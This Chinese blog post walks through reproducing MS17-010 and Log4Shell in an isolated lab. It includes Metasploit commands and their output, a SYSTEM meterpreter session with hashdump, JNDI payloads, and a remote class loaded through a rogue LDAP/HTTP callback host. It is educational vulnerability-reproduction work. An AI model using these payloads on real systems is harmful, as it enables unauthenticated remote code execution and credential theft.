---
title: 两个经典漏洞复现记录：MS17-010 与 Log4Shell
date: 2026-12-07 16:30:00
categories:
  - 网安
tags:
  - 漏洞复现
  - MS17-010
  - Log4Shell
  - 渗透测试
---
> 实验台：Windows 物理机 + VMware Workstation（Kali）+ vulhub
> 原则：只在隔离网段操作，不对任何真实系统发包

这是 CVE 复现清单里的前两个。选它们不是因为简单，是因为这两个漏洞几乎覆盖了两种完全不同的攻击思路：一个是**协议层的二进制溢出**，一个是**应用层的字符串解析**。

两个都是按"先看清楚、再打穿"的顺序做的。MS17-010 那边我盯着的是内核池怎么被摆出来的，Log4Shell 那边盯着的是同一条字符串在三个窗口里各留下什么痕迹。每打一步都留了能对得上的输出，哪一环断了，看日志就知道停在哪。

先说一下实验台，因为两个漏洞用的环境完全不一样：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/03-lab-topology.png" alt="实验台拓扑" style="width:50%;">

设计上 Docker 负责 Web 类靶场（起停快，打崩了 `down -v` 重来），VMware 负责系统类靶场（SMB、RDP、内核漏洞只能在真 Windows 里打）。靶机必须隔离，不然后面所有操作都失去意义。

两个漏洞的网络走向不一样，这点要先讲清楚：Log4Shell 是 Windows 物理机 → Kali 虚拟机 → Kali 里的容器，容器要**回连**到物理机的 8000 端口下载类，所以这条路必须通；MS17-010 是 Kali → Win7 虚拟机的 445 端口，单向的。前者多一层 NAT，日志里看到的源地址会被换掉，后面专门讲；后者干净，一进一出。

> 整台实验台的地址统一成 `192.168.246.0/24` 这一段：Windows 物理机 `192.168.246.1`，Kali `192.168.246.128`，Win7 靶机 `192.168.246.130`。你照着自己机器的实际地址换，别照抄。

---

## 一、MS17-010 永恒之蓝

### 1. 这是什么

CVE-2017-0144，漏洞在 Windows 的 **SMBv1 服务**里。具体是 `srv.sys` 在处理 `NT Trans` / `Trans2` 请求时，把 FEA（Full Extended Attribute，完整扩展属性）列表从 OS/2 格式转成 NT 格式的过程中，长度计算用了 16 位整数。

公开分析里给的两个函数是 `SrvOs2FeaListSizeToNt` 和 `SrvOs2FeaListToNt`。前者算"转换后需要多大缓冲区"，后者真正做转换。问题在于：长度字段被截断成 16 位，一个声称 0x10000 字节的列表会被算成 0 字节，于是分配了一个很小的缓冲区；但转换函数按原始长度去遍历和拷贝，直接写穿。

一句话描述：**攻击者不用任何凭证，只要 445 端口能通，发一个精心构造的 SMB 包，就能在内核态触发非分页池溢出，进而控制执行流。**

几个关键点：

| 项目 | 内容 |
| --- | --- |
| 影响系统 | SMBv1 实现：Vista / 7 / 8.1 / 10 及对应 Server 版本。实际复现最稳的是 Win7 SP1 x64 和 Server 2008 R2 x64 |
| 攻击条件 | 445 端口可达，SMBv1 开启 |
| 是否需要认证 | 不需要，匿名会话就够 |
| 漏洞位置 | 内核态，`srv.sys` |
| 危害 | SYSTEM 权限远程代码执行，可蠕虫化 |
| 补丁 | MS17-010（2017 年 3 月） |

为什么说它"可蠕虫化"：WannaCry 就是靠它自己扫自己传的。不用人点，一个包打过去就中。

### 2. 原理：SMB 会话里到底发生了什么

先看整条链，后面每一步再拆开说：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/01-ms17-chain.png" alt="MS17-010 利用链" style="width:50%;">

SMBv1 建一个会话，正常流程是：

```
NEGOTIATE      →  协商方言，客户端说"我支持 SMB1"
SESSION_SETUP  →  建会话，这里可以用匿名
TREE_CONNECT   →  连到某个共享，比如 IPC$
NT TRANS       →  发具体操作请求
```

前两步都是完全合法的。关键在于 **SESSION_SETUP 允许匿名**，也就是说攻击者手里一个账号都没有，也能把会话建起来。这是这个漏洞能"无认证 RCE"的前提。

然后到了 `NT Trans`。SMB 协议里，`NT Trans` 请求可以带一组"扩展属性"（FEA），每个属性有一个名字、一个值、一个长度。服务端处理时，需要先根据客户端给的长度，在内核的非分页池里分配缓冲区。

问题就出在这里：代码里对长度的处理和实际拷贝时用的长度对不上。攻击者给一个经过精心计算的长度值，服务端分配了一块比预期小的缓冲区，然后把超长的数据拷进去——**非分页池溢出**。

溢出之后控制什么？内核池里紧挨着缓冲区的是各种内核对象和函数指针。溢出数据覆盖到这些结构，就能劫持执行流。公开的利用通常是这样：

1. 先用一批请求做**池布局**（heap grooming），让目标缓冲区落在可控的位置
2. 发触发请求，溢出覆盖相邻对象的函数指针
3. 劫持到一个 ROP 链（因为 SMEP/SMAP 之类会拦直接跳 shellcode）
4. ROP 关掉保护、跳到 shellcode
5. shellcode 反连回来

所以整个利用不是一个包打穿，是一串包的组合。这也是为什么 MSF 模块跑起来会有一小段等待。

> 补充一个容易混的点：网上很多文章说"永恒之蓝会植入 DoublePulsar 后门，重启不掉"。这说的是 **Equation Group 原版武器**（EternalBlue 负责溢出，DoublePulsar 负责驻留）。MSF 的 `ms17_010_eternalblue` 模块只做溢出 + 反连，**不写后门**。所以靶机重启之后 meterpreter 就断了，这是正常的，不是打失败了。

### 3. 搭环境

这个漏洞 Vulhub 没有，因为 Docker 做不了内核漏洞，得自己装一台 Win7。

靶机选 **Windows 7 SP1 x64**，内存给 2G 就够，网络跟 Kali 放同一个 VMnet。系统装完先做三件事：关防火墙（或者至少放行 445）、关自动更新、**立刻拍一张快照**。快照这一步不是可选项，后面会讲到，池溢出把内核打崩是常态，没有快照就得重装系统。

装完还得确认一件事：Win7 默认不一定开着 SMBv1，而且现在网上很多补丁整合版的镜像，MS17-010 早就打上了，你打半天打不中，其实是漏洞根本不在。在靶机上开个 cmd，敲 `sc query mrxsmb10`，状态是 `RUNNING` 就说明 SMBv1 驱动在跑；如果返回 1060 或者 STOPPED，去「控制面板 → 程序和功能 → 启用或关闭 Windows 功能」里把「SMB 1.0/CIFS 文件共享支持」勾上，重启。

> `mrxsmb10` 是驱动名，不是功能开关。有些精简版系统开了 SMB1 也查不到这个驱动，所以它只当参考。真正可靠的判断是下一步的 nmap，那个是直接问协议层的。

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/22-ms17-smbv1.png" alt="Win7 上确认 SMBv1 驱动在跑" style="width:50%;">

`STATE : 4 RUNNING`，这一行对上，说明靶机的 SMBv1 是活的，445 那头有东西能接。

### 4. 先确认它真能打

环境搭好别急着上 MSF，先用 nmap 探一下。这一步只要几秒，能省掉后面一大半的瞎猜：

```bash
nmap -p 445 --script smb-vuln-ms17-010 192.168.246.130
```

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/09-ms17-nmap.png" alt="nmap 直接判定 VULNERABLE" style="width:50%;">

看到 `State: VULNERABLE`，445 是 open，这台机器就能打。这个脚本不是猜的，它会按 MS17-010 的特征真的发一次探测包，看服务端怎么回应——所以它比"系统版本对不对"这种间接判断可靠得多。

如果这里是 `State: LIKELY VULNERABLE` 或者干脆没输出，先别往下走。要么补丁已经打上了，要么 SMBv1 没开，回上一步查。

### 5. 用 MSF 打

这里有个几乎人人都要先误会一遍的地方，先说清楚：**用 MSF 打永恒之蓝，不需要你自己写利用链。** 池布局、SMBv1 和 SMBv2 混着发、ROP、shellcode 注入，全都封装在模块里了，你要做的只有填两个地址。

网上那些"永恒之蓝要自己写链"的文章，说的是**从零分析这个漏洞、手写 PoC**，跟用 MSF 复现完全是两件事。复现阶段不用碰那部分，等你想研究漏洞本身了，再回头看第 2 节的原理。

Kali 上敲 `msfconsole`，进去之后：

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.246.130
set LHOST 192.168.246.128
```

`RHOSTS` 是靶机，`LHOST` 是 Kali 自己——这个地址靶机要能连回来，填错了会一直卡在最后一步。

先 `check`：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/10-ms17-msf-check.png" alt="MSF check 判定可打" style="width:50%;">

`check` 的输出只有三种，第一种才能继续：

```text
[+] Host is likely VULNERABLE to MS17-010! - Windows 7 Ultimate 7601 Service Pack 1 x64 (64-bit)
[-] Host does NOT appear vulnerable.
[-] Unable to properly detect if host is vulnerable.
```

> 网上有些教程写的是 `Host is likely PATCHED`，这个字符串在模块源码里根本没有，别照着找。

`check` 过了再 `run`。这一跑，模块会把自己的每一步都打出来：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/11-ms17-run.png" alt="run 的完整过程" style="width:50%;">

```
[*] Started reverse TCP handler on 192.168.246.128:4444
[+] 192.168.246.130:445 - The target is vulnerable.
[*] 192.168.246.130:445 - Connecting to target for exploitation.
[+] 192.168.246.130:445 - Connection established for exploitation.
[+] 192.168.246.130:445 - Target OS selected valid for OS indicated by SMB reply
[*] 192.168.246.130:445 - CORE raw buffer dump (42 bytes)
[*] 192.168.246.130:445 - 0x00000000  57 69 6e 64 6f 77 73 20 37 20 55 6c  Windows 7
[+] 192.168.246.130:445 - Target arch selected valid for arch indicated by DCE/RPC reply
[*] 192.168.246.130:445 - Trying exploit with 12 Groom Allocations.
[*] 192.168.246.130:445 - Sending all but last fragment of exploit packet
[*] 192.168.246.130:445 - Starting non-paged pool grooming
[+] 192.168.246.130:445 - Sending SMBv2 buffers
[+] 192.168.246.130:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 192.168.246.130:445 - Sending final SMBv2 buffers.
[*] 192.168.246.130:445 - Sending last fragment of exploit packet!
[*] 192.168.246.130:445 - Receiving response from exploit packet
[+] 192.168.246.130:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] 192.168.246.130:445 - Sending egg to corrupted connection.
[*] 192.168.246.130:445 - Triggering free of corrupted buffer.
[*] Sending stage (200774 bytes) to 192.168.246.130
[*] Meterpreter session 1 opened (192.168.246.128:4444 -> 192.168.246.130:49187)
```

`ETERNALBLUE overwrite completed successfully` 这一行出来，就说明溢出成功了；`Meterpreter session 1 opened` 是 shell 到手。

这一串日志别急着跳过，它本身就是原理。中间那三行连起来看：

- **`Sending SMBv2 buffers`** —— 先用 SMBv2 发一批缓冲区，把内核非分页池的布局摆成想要的样子。这就是"池布局"（heap grooming），让目标位置变得可预测。
- **`Closing SMBv1 connection creating free hole`** —— 把 SMBv1 连接关掉，释放它占的那块池内存，于是在 SMBv2 缓冲区旁边留出一个"洞"。
- **`Sending last fragment of exploit packet`** —— 最后那个分片正好填进这个洞，溢出就精确地覆盖到 SMBv2 缓冲区的池头上。

为什么要分 SMBv1 和 SMBv2 两个协议干两件事？因为 SMBv1 单条消息最大 64KB，装不下整个利用载荷，得切成分片发；而溢出本身只发生在 SMBv1 的 `NT Trans` 里。所以 SMBv2 负责摆池子，SMBv1 负责打。

还有两个数字值得记一下。`Trying exploit with 12 Groom Allocations.` 里的 12 不是写死的，是模块的默认值；失败重试的时候会按 5 递增，所以日志里看到 12 变成 17，那是它在自动重试，不是出错。另外 payload 默认注入 `spoolsv.exe`（打印后台服务），Win7 默认开着，精简系统要是把它关了，就会卡在最后收不到 shell。

> 正因为整条链依赖精确的池布局，装了某些第三方补丁或者杀软的机器上成功率会明显下降。复现失败不一定是环境搭错了，可能只是池没摆对，重跑几次或者换个干净快照再试。

### 6. 拿到 shell 之后

会话一起来，先确认自己是谁：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/12-ms17-system.png" alt="getuid、sysinfo 和 hashdump" style="width:50%;">

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > sysinfo
Computer        : WIN7-TARGET
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64

meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:****************************:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:****************************:::
```

`getuid` 直接是 `NT AUTHORITY\SYSTEM`，不用提权，一步到位。这是内核漏洞的特征——溢出发生在 ring0，拿到的本来就是最高权限，跟 Web 漏洞那种先拿 webshell 再想办法提权完全不是一个量级。

`hashdump` 能读出 `Administrator:500:` 这一行，说明 SAM 也读到了。真实的哈希别往博客上贴，靶机的也一样——练手时贴惯了，习惯就成了。

### 7. 打完补丁再打一次

验证一个漏洞最有力的方式，是做一次只有补丁这一个变量的对照。

在靶机上把 MS17-010 补丁装上（或者干脆开 Windows Update 打到最新），然后同样的命令再打一次：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/13-ms17-patched.png" alt="打补丁之后" style="width:50%;">

```
msf6 exploit(windows/smb/ms17_010_eternalblue) > check
[-] 192.168.246.130:445 - Host does NOT appear vulnerable.

msf6 exploit(windows/smb/ms17_010_eternalblue) > run
[-] 192.168.246.130:445 - Exploit aborted due to failure: not-vulnerable: Target is not vulnerable, aborting...
[*] Exploit completed, but no session was created.
```

同一个靶机、同一条命令、同一段网络，唯一的变化就是那个补丁。这种对照比看十篇文章都有说服力——它直接告诉你"补丁到底修没修住"。

做完记得把快照还原回去，不然下次就没得打了。

### 8. 容易卡住的四个点

**第一，打完 meterpreter 断了，重连不上。**

池溢出会破坏内核，靶机蓝屏重启是正常现象。而且 MSF 这个模块只做溢出加反连，**不写后门**——网上说的"重启不掉的后门"是 DoublePulsar，那是 Equation Group 原版武器里的另一件东西，跟这个模块无关。所以重启之后什么都没有，这是对的。唯一的办法就是打之前拍好快照，崩了还原再打。

**第二，nmap 说 vulnerable，MSF 打不中。**

按顺序查三件事：靶机是不是 64 位（模块源码里写死了只支持 x64，32 位直接拒绝）；`LHOST` 是不是靶机能回连到的地址（填 `127.0.0.1` 会一直卡在 `Sending stage`）；`spoolsv.exe` 在不在跑。

**第三，VMware 网络模式选错。**

靶机是「仅主机」、Kali 是 NAT，两边就不在一个网段，445 根本通不了。确认方法很土但有效：靶机上 `ipconfig`，Kali 上 `ifconfig`，看是不是同一网段。不是就改网络模式，别想着加路由——隔离环境里加路由是给自己挖坑。

**第四，把"复现"和"自己写利用"混在一起。**

这是最常见的一种卡法：以为必须先手写一条链才能打。MSF 模块就是那条链的成品，`run` 就是在用它。手写 PoC 属于漏洞研究，不是复现的前置条件。

### 9. 补丁是怎么修的

MS17-010 的补丁改了 `srv.sys` 里 `SrvOs2FeaListToNt` 这一族函数。核心变化是**长度字段从 16 位扩到 32 位**，并且在转换前校验"声称的长度"和"实际遍历到的长度"是否一致，不一致就直接返回错误，不再往下拷贝。

这个修法很有代表性：漏洞不是"忘了检查"，而是**检查时用的数据类型装不下真实值**。这类截断型漏洞在 C 代码里非常常见，看补丁的时候要特别留意 `USHORT` 到 `ULONG` 的转换点。

看补丁 diff 的意义在于：它告诉你"信任客户端给的长度"这件事本身就是错的。同一个驱动里如果有别的路径也这么干，那就是下一个漏洞。

---

## 二、Log4Shell

### 1. 这是什么

CVE-2021-44228，漏洞在 **Apache Log4j2** 的 JNDI 功能里。

一句话描述：**log4j 在打印日志时，会解析字符串里的 `${...}` 表达式。如果用户输入被原样打进了日志，攻击者就能通过 `${jndi:ldap://...}` 让服务器去连自己的 LDAP 服务，然后加载并执行远程类。**

这个漏洞之所以炸，是因为 log4j 的覆盖面太广了——只要某个 Java 应用用 log4j 打日志，并且记录了用户可控的输入，就能打。不需要上传文件，不需要登录，甚至不需要目标暴露特殊接口。

| 项目 | 内容 |
| --- | --- |
| 影响组件 | log4j-core 2.0-beta9 ~ 2.14.1 |
| 攻击条件 | 用户输入被 log4j 记录 |
| 是否需要认证 | 不需要 |
| 危害 | 远程代码执行 |
| 修复 | 升级到 2.17.1+。只升到 2.15.0 是不够的，它被 CVE-2021-45046 绕过了 |

### 2. 原理：一条字符串是怎么变成 shell 的

先看整条链：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/02-log4shell-chain.png" alt="Log4Shell 利用链" style="width:50%;">

payload 长这样：

```
${jndi:ldap://192.168.246.1:1389/cn=Probe,dc=example,dc=com}
```

拆开看三部分：

- `${jndi:` —— 告诉 log4j 这是一个 JNDI 查找表达式
- `ldap://192.168.246.1:1389` —— JNDI 要去连的地址，也就是我 Windows 机器上的 LDAP 服务
- `/cn=Probe,dc=example,dc=com` —— 要查的 DN，LDAP 服务在这个条目上挂了一个指向 `Probe` 类的引用

完整流程：

1. **注入**：把这段字符串塞进任何会被 log4j 记录的地方。请求头（`User-Agent`、`X-Forwarded-For`）、URL 参数、表单、用户名，都行。这次用的是 Solr 的 `action` 参数。
2. **解析**：log4j 打印日志时看到 `${...}`，会去解析。这是 log4j2 的 **Lookup 机制**，本来是为了让日志里能引用环境变量、系统属性这类东西，比如 `${java:version}`。
3. **JNDI 查找**：解析到 `jndi:` 前缀，log4j 就发起一次 JNDI 查找。JNDI 是 Java 的命名和目录服务接口，支持 LDAP、RMI 等协议。
4. **回连**：靶机的 log4j 去连我的 LDAP 服务。这一步在我的 LDAP 日志里能看到，是"打中了"的直接证据。
5. **返回 codebase**：LDAP 服务返回一个"引用"（Reference），告诉靶机："这个类不在你本地，去 `http://192.168.246.1:8000/` 下载。"
6. **加载执行**：靶机 JNDI 去 HTTP 服务下载 `Probe.class`，加载并实例化。类的静态代码块里就是任意代码。

关键点：**远程加载类这一步是 Java JNDI 自带的特性，不是 log4j 写的**。log4j 的问题在于它把"解析 `${}`"这件事应用到了**日志消息本身**上——而日志消息里必然包含用户输入。一个本来只该处理开发者写的配置字符串的解析器，被喂了攻击者控制的内容。

所以漏洞的本质是"把解析器用在了不可信数据上"，而不是"某个字符没过滤"。这也是为什么打补丁那么难：`${}` 里能嵌套 `${}`，能拼接字符串，能调不同的 Lookup 前缀（`jndi:` / `lower:` / `env:` / `sys:`）。你封一个前缀，换个写法照样能拼出 `jndi` 来。**过滤永远追不上语法。**

### 3. 搭环境：Windows 物理机打 Kali 里的容器

这次攻击端和靶端分在两台机器上，布局是这样：

| 角色 | 地址 | 干什么 |
| --- | --- | --- |
| 攻击机（Windows 物理机） | `192.168.246.1`（VMnet8） | 发 curl，跑 LDAP 和 HTTP 服务 |
| 靶机（Kali 虚拟机） | `192.168.246.128` | 跑 Docker，Solr 容器映射 8983 |
| 靶机里的容器 | `172.20.0.2` | 真正有漏洞的 Solr 进程 |

这样排的好处很实际：curl 的输出和 LDAP、HTTP 两个服务的日志都在 Windows 的窗口里，靶机的文件在 Kali 的 `docker exec` 里——几块窗口同时看着，哪一环断了立刻就能看出来。全塞在一台机器上的话，你看到的永远是"没反应"，分不清是没发出去还是没收到。

Kali 上起靶场：

```bash
cd ~/vulhub/log4j/CVE-2021-44228
docker compose up -d
docker compose ps
```

服务名是 `solr`。起来之后先记三个数，后面每一步都要用到：

```bash
docker compose exec solr java -version
docker compose exec solr ls /opt/solr/server/lib/ext/ | grep log4j
curl -s http://127.0.0.1:8983/solr/admin/info/system?wt=json | grep -o '"solr-spec-version":"[^"]*"'
```

```text
openjdk version "1.8.0_102"
OpenJDK Runtime Environment (build 1.8.0_102-8u102-b14.0.1-3-b14)
log4j-core-2.14.1.jar
"solr-spec-version":"8.11.0"
```

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/21-l4j-env.png" alt="靶场起来，三个版本号对上" style="width:50%;">

`docker compose ps` 看到 `Up`，`lib/ext` 里躺着 `log4j-core-2.14.1.jar`，`solr-spec-version` 是 `8.11.0`——三个数一起对，靶场才算真的准备好。三个里面最要紧的是 `1.8.0_102` 这个 JDK 版本。JDK 8u191 之后，JNDI 默认不再允许从远程地址加载类，`com.sun.jndi.ldap.object.trustURLCodebase` 变成了 `false`。8u102 在这条分界线之前，所以这个靶场不需要任何额外参数就能远程加载类——这就是 vulhub 选这个镜像的原因。

从 Windows 上确认能通：

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://192.168.246.128:8983/solr/
```

`200` 就行。

### 4. 先确认它真的会解析 `${}`

这一步我建议别跳。在起 LDAP 服务之前，先证明靶机确实会把 `${...}` 求值——不然后面所有失败都可能是"压根没解析"，排查方向完全不一样。

Solr 的 `/solr/admin/cores` 接口有个 `action` 参数，它会被原样写进日志。拿它当探针：

```bash
curl -s -g 'http://192.168.246.128:8983/solr/admin/cores?action=${java:version}'
curl -s -g 'http://192.168.246.128:8983/solr/admin/cores?action=${env:HOSTNAME}'
curl -s -g 'http://192.168.246.128:8983/solr/admin/cores?action=${date:yyyy}'
```

返回的是 400，但 body 里写着：

```text
Unsupported operation: version
Unsupported operation: HOSTNAME
Unsupported operation: yyyy
```

注意看：`${java:version}` 变成 `version`，`${env:HOSTNAME}` 变成 `HOSTNAME`。前缀被剥掉了，后面的参数被当成操作名报了出来。**这说明 log4j 已经把它当表达式处理过了**，只是 lookup 的结果拼回去之后，Solr 不认识这个"操作名"。

这里我一开始判断错了一次：看到 `Unsupported operation: ldap://...`，我以为 `${jndi:...}` 没被解析。后来用一个拼接的 payload 才看清：

```bash
curl -s -g 'http://192.168.246.128:8983/solr/admin/cores?action=AAA${jndi:ldap://192.168.246.1:13899/x}BBB'
```

```text
Unsupported operation: AAAldap://192.168.246.1:13899/xBBB
```

`AAA` 和 `BBB` 都还在，中间那段 `${jndi:` 和 `}` 没了——替换发生了，`jndi:` 这个 lookup 前缀被消费掉，剩下的地址作为结果拼了进去。所以 400 和"没打中"完全是两回事。

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/19-l4j-solr-probe.png" alt="三个 lookup 全被求值" style="width:50%;">

三条命令回来三行红字，参数原样被当成操作名抛出来；最后那条拼接的，`AAA`、`BBB` 都在，中间的 `${jndi:...}` 被吃掉，换成裸地址——这就是"替换确实发生了"最直接的证据。

为了确认回连确实发生了，我在 Windows 上起了一个最土的 TCP 监听：十来行 Python，`bind` 一个端口，`accept` 到一个连接就往日志里记一行地址，然后立刻关掉。它不实现任何协议，也不回任何东西——**只回答一个问题：有没有人连过来。**

把 payload 里的端口换成这个监听的 13899 打过去，日志里就多了两行：

```text
listening
HIT ('192.168.246.128', 34698)
HIT ('192.168.246.128', 34702)
```

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/20-l4j-tcp-hit.png" alt="TCP 监听收到靶机回连" style="width:50%;">

容器主动连出来了。这个监听不实现 LDAP，所以连接立刻断掉——但这一条就够了：**能连过来，说明 `jndi:` 这个 lookup 真的被触发了**。先证明这一步，再去调 LDAP 服务本身，排查会快很多。

这里有个容易看懵的地方：连过来的地址是 `192.168.246.128`，也就是 Kali 的地址，不是容器的 `172.20.0.2`。原因是容器的出网流量要经过 Kali 的 NAT，到了 Windows 这边源地址已经被换成了 Kali。想看容器自己的地址，得在 Kali 上抓包或者看 `docker logs`。**日志里的源地址是经过 NAT 之后的，别拿它当容器的真实 IP。**

### 5. 准备攻击端：一个类、两个服务（都在 Windows 上）

这一步要做的东西其实只有三件，都是我自己写的，加起来不到一百行：

1. **一个会被靶机下载执行的类**（`Probe.class`）——放在一个 HTTP 目录里，靶机会来取；
2. **一个假的 LDAP 服务**——靶机连上来时，它回答"你要的类在那边那个 HTTP 地址上"；
3. **一个 HTTP 服务**——就是最普通的 `python -m http.server`，只负责把 `Probe.class` 发出去。

关键在第 2 件：LDAP 不是用来存数据的，在这里它只干一件事——把"去这个地址下载类"这句话传给靶机。我把这句话写死在一条记录上，靶机按 DN 查过来，就能拿到。

**第一步，写要被加载的类。**

```java
// Probe.java —— 只保留核心那几行
public class Probe {
    static {
        try {
            String marker = System.getProperty("java.io.tmpdir")
                    + File.separator + "jndi-probe.txt";
            Files.write(Paths.get(marker),
                    ("loaded-by-jndi " + System.currentTimeMillis()).getBytes("UTF-8"));
        } catch (Exception e) { e.printStackTrace(); }
    }
}
```

就这么点东西：类里没有任何方法，只有一个静态代码块，往临时目录里写一行字。**静态块在类被加载的那一刻就执行**，不需要 `main`，不需要实例化——"加载"这个动作本身就是执行。真实攻击会在这里换成 `Runtime.getRuntime().exec(...)`，我这里换成写文件，是为了让证据留下来、能看见。

这里有个我踩过的坑：`System.getProperty("java.io.tmpdir")` 在 Linux 上返回的是 `/tmp`，**不带结尾斜杠**。我第一次直接拼 `"jndi-probe.txt"`，文件落到 `/tmpjndi-probe.txt`，然后我去 `cat /tmp/jndi-probe.txt` 看到空的，白白以为利用失败半小时。加个 `File.separator` 就好。

**第二步，编译，注意字节码版本。**

我 Windows 上装的是 JDK 25，`javac` 默认产物是 major 69，靶机是 JDK 8，加载时直接 `UnsupportedClassVersionError`。所以必须显式指定目标版本，然后看一眼产物对不对：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/15-l4j-compile.png" alt="编译并确认字节码版本" style="width:50%;">

`major version: 52` 就是 Java 8。这一步不检查的话，后面会看到一个特别误导人的"类加载失败"，你会以为是 JNDI 被拦了。

**第三步，起 LDAP 服务。**

用 UnboundID 的 LDAP SDK，核心就一句——往目录里加一条带 `javaNamingReference` 的记录：

```java
ds.add("dn: cn=" + cls + ",dc=example,dc=com",
       "objectClass: javaNamingReference",
       "javaClassName: " + cls,          // 目标类的全名
       "javaFactory: "   + cls,          // 用哪个工厂类实例化
       "javaCodeBase: "  + codebase);    // 去哪下载 .class
```

`javaCodeBase` 就是那个 HTTP 地址。靶机读到这条记录，就会按这个地址去下载 `Probe.class`。另外给它挂了个访问日志的 handler，每来一个连接打一行——**这个日志就是"打中了"的直接证据**，后面全靠它。

**第四步，三个窗口各就各位。**

窗口 1 发类：

```bash
cd /c/l4j/web && python -m http.server 8000
```

窗口 2 起 LDAP：

```bash
cd /c/l4j/run && MSYS_NO_PATHCONV=1 java -cp "C:\l4j\run;C:\l4j\unboundid-ldapsdk-4.0.9.jar" LdapRef 1389 http://192.168.246.1:8000/ Probe
```

起来以后是这样的，停在最后一行不动就对了：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/16-l4j-ldap.png" alt="LDAP 服务起好，等靶机连过来" style="width:50%;">

> Git Bash 里起 Java 有两个坑，我两个都踩了：classpath 分隔符要用 Windows 的 `;` 和盘符路径，不是 Linux 的 `:`；而且 Git Bash 会把 `C:\...` 里的反斜杠和冒号当路径去转换，所以前面要加 `MSYS_NO_PATHCONV=1`。不加就报 `NoClassDefFoundError: com/unboundid/ldap/listener/InMemoryDirectoryServerConfig`——看着像 jar 没下对，其实只是路径被改了。

> `codebase` 写的是 `192.168.246.1`，Windows 物理机的地址。因为要下载类的是**靶机里的容器**，它得能连回 Windows。写成 `127.0.0.1` 的话，容器会去连它自己，什么都不会发生。这是跨机器复现最容易错的一处。

**起服务之前先验一条**：在 Kali 上让容器去 curl 一下 `http://192.168.246.1:8000/Probe.class`，必须回 `200`。回 `000` 就是 Windows 防火墙挡了 8000，别往下走，先解决这个。

### 6. 打：先在浏览器地址栏里手搓一发

先把结论放这儿：**同一个 payload，浏览器地址栏里回车就能打通，用 curl 反而要多加一个参数。** 差别不在靶机，在发送端。

#### 6.1 手搓：地址栏里贴，回车

Edge 打开这个地址，逗号保持原样，不转义：

```text
http://192.168.246.128:8983/solr/admin/cores?action=${jndi:ldap://192.168.246.1:1389/cn=Probe,dc=example,dc=com}
```

页面回来一段 JSON，`status` 是 400，`msg` 里是完整的 DN：

<img src="/tupian/posts/%E4%B8%A4%E4%B8%AA%E7%BB%8F%E5%85%B8%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0%E8%AE%B0%E5%BD%95-MS17-010%E4%B8%8ELog4Shell/06-browser-raw.png" alt="Edge 地址栏手搓，原样逗号" style="width:50%;">

```json
{"responseHeader":{"status":400,"QTime":0},
 "error":{"msg":"Unsupported operation: ldap://192.168.246.1:1389/cn=Probe,dc=example,dc=com","code":400}}
```

